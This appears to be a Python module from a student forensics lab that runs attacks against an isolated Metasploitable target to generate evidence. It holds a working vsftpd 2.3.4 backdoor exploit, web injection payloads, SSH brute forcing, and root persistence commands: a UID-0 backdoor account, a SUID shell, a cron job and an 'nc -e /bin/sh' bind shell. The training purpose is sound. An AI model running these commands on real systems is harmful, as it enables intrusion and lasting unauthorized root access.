"""Lab attack simulation for CET332 Project 11.

These helpers run a small set of well-known exercises against an ISOLATED
Metasploitable training target so that the investigation side of this program
has real artifacts to find. Every target is checked with ``check_target`` first,
so only a private lab address is ever touched. Nothing here runs on its own:
the GUI calls it when the student picks an attack and presses Run.

Each call is bounded by a timeout, so a slow or dead target can never hang the
program.
"""
import http.client
import os
import socket
import subprocess
import shutil

from .collect import ASKPASS, SSH_OPTS, check_target

# The few TCP ports a quick scan touches when nmap is not available. More than
# analyze.SCAN_PORTS, so the capture still shows up as a port scan.
_FALLBACK_PORTS = [21, 22, 23, 25, 53, 80, 111, 139, 445, 512, 513, 514, 1099,
                   1524, 2049, 3306, 3632, 5432, 5900, 6000, 6667, 8009, 8180]

# Host-based persistence: name -> (label, remote shell command). Run as root on
# the target through the collector's SSH (sudo). Each command prints a short
# proof of what it did, and is written so a second run does not pile up.
PERSIST = {
    "account": ("Create backdoor root account",
                "PATH=/usr/sbin:/sbin:/usr/bin:/bin:$PATH; "
                "useradd -o -u 0 -g 0 -M backdoor 2>/dev/null || "
                "echo 'backdoor::0:0:backdoor:/root:/bin/sh' >> /etc/passwd; "
                "grep '^backdoor:' /etc/passwd || echo 'backdoor not added'"),
    "suid": ("Plant SUID root shell at /tmp/rootsh",
             "cp /bin/dash /tmp/rootsh && chmod 4755 /tmp/rootsh && ls -l /tmp/rootsh"),
    "cron": ("Add a malicious cron job",
             "grep -q '#labcron' /etc/crontab || "
             "printf '* * * * * root /tmp/rootsh #labcron\\n' >> /etc/crontab; "
             "tail -n1 /etc/crontab"),
    "listener": ("Open a backdoor listener on port 1337",
                 "pgrep -f 'nc -lp 1337' >/dev/null || "
                 "(setsid sh -c 'nc -lp 1337 -e /bin/sh' >/dev/null 2>&1 &); "
                 "sleep 1; (netstat -tlnp 2>/dev/null || ss -tlnp) | grep ':1337' || echo 'listener starting'"),
}

PERSIST_KEYS = list(PERSIST)

# Everything the student can choose, in order, as (key, label).
MENU = ([("scan", "Port scan (nmap)"),
         ("webscan", "Web vulnerability scan"),
         ("vsftpd", "vsftpd 2.3.4 backdoor exploit"),
         ("brute", "SSH password guessing (brute force)")]
        + [(k, v[0]) for k, v in PERSIST.items()])

# Web requests a scanner would send: a scanner User-Agent plus a few classic
# injection patterns. The paths are URL-encoded so the request line is valid;
# the analyzer decodes them before matching.
_WEB_PATHS = [
    "/",
    "/admin/",
    "/phpMyAdmin/",
    "/this-page-does-not-exist-404",
    "/index.php?id=1%27%20OR%20%271%27%3D%271",            # SQL injection
    "/page?file=../../../../etc/passwd",                   # path traversal
    "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",       # XSS
    "/cmd.php?x=%3B%20id",                                 # command injection
    "/?-d%20allow_url_include%3D1",                        # PHP-CGI argument injection
]


def label(key):
    return dict(MENU)[key]


def port_scan(target, log=print):
    """Scan the target so the capture records a port sweep."""
    ip = check_target(target)
    if shutil.which("nmap"):
        log(f"nmap -sS -F {ip}")
        p = subprocess.run(["nmap", "-sS", "-F", "-n", ip], capture_output=True,
                           text=True, timeout=180)
        log(p.stdout.strip() or p.stderr.strip())
    else:
        log(f"Connect scan of {len(_FALLBACK_PORTS)} ports on {ip} (nmap not installed)")
        openp = []
        for port in _FALLBACK_PORTS:
            s = socket.socket()
            s.settimeout(0.4)
            try:
                if s.connect_ex((ip, port)) == 0:
                    openp.append(port)
            finally:
                s.close()
        log("Open ports: " + (", ".join(map(str, openp)) or "none answered"))


def vsftpd_backdoor(target, log=print):
    """Trigger the vsftpd 2.3.4 backdoor: a ':)' in the username opens a root
    shell on port 6200. The connection is what the analyzer looks for."""
    ip = check_target(target)
    log(f"Triggering vsftpd backdoor on {ip}:21")
    try:
        ftp = socket.create_connection((ip, 21), timeout=6)
        ftp.settimeout(6)
        ftp.recv(256)
        ftp.sendall(b"USER lab:)\r\n")
        ftp.recv(256)
        ftp.sendall(b"PASS lab\r\n")
        try:
            ftp.recv(256)
        except socket.timeout:
            pass
        ftp.close()
    except OSError as e:
        log(f"Could not reach the FTP service: {e}")
        return
    try:
        root = socket.create_connection((ip, 6200), timeout=6)
        root.settimeout(6)
        root.sendall(b"id; uname -a\n")
        out = root.recv(1024).decode(errors="replace").strip()
        root.close()
        log("Root shell on port 6200: " + (out or "(opened)"))
    except OSError:
        log("Port 6200 did not open - the backdoor may be patched, but the attempt is on record.")


def web_scan(target, log=print, port=80):
    """Send scanner-style and injection HTTP requests so the web log records them."""
    ip = check_target(target)
    log(f"Web vulnerability scan of {ip}:{port}")
    sent = 0
    for path in _WEB_PATHS:
        try:
            conn = http.client.HTTPConnection(ip, port, timeout=5)
            conn.request("GET", path, headers={"User-Agent": "Nikto/2.1.5 (web scanner)"})
            resp = conn.getresponse()
            resp.read()
            conn.close()
            sent += 1
        except OSError:
            pass
    if sent:
        log(f"Sent {sent}/{len(_WEB_PATHS)} requests (scanner User-Agent + SQLi, traversal, XSS, command injection)")
    else:
        log(f"No web server answered on {ip}:{port} - the attempt is still on record if the port is open")


def brute_force(target, known_hosts, log=print, attempts=6, user="hacker"):
    """Hammer SSH with a wrong password so the auth log shows a brute-force burst."""
    ip = check_target(target)
    os.chmod(ASKPASS, 0o755)
    env = {**os.environ, "LAB_SSH_PASS": "WrongPass!" + "x" * 4,
           "SSH_ASKPASS": ASKPASS, "SSH_ASKPASS_REQUIRE": "force"}
    argv = ["ssh", *SSH_OPTS, "-o", f"UserKnownHostsFile={known_hosts}",
            "-o", "BatchMode=no", f"{user}@{ip}", "true"]
    log(f"Guessing the SSH password for '{user}'@{ip} ({attempts} attempts)")
    failed = 0
    for _ in range(attempts):
        p = subprocess.run(argv, input=b"", capture_output=True, timeout=20, env=env)
        if p.returncode != 0:
            failed += 1
    log(f"{failed}/{attempts} login attempts were rejected - a classic brute-force pattern in auth.log")


def persist(key, remote, log=print):
    """Run one host-based persistence command on the target (as root)."""
    if key not in PERSIST:
        raise ValueError(f"Unknown attack: {key}")
    label_text, cmd = PERSIST[key]
    log(label_text)
    out, _rc, err = remote.run(cmd)
    text = out.decode(errors="replace").strip() or err or "done"
    log(text)
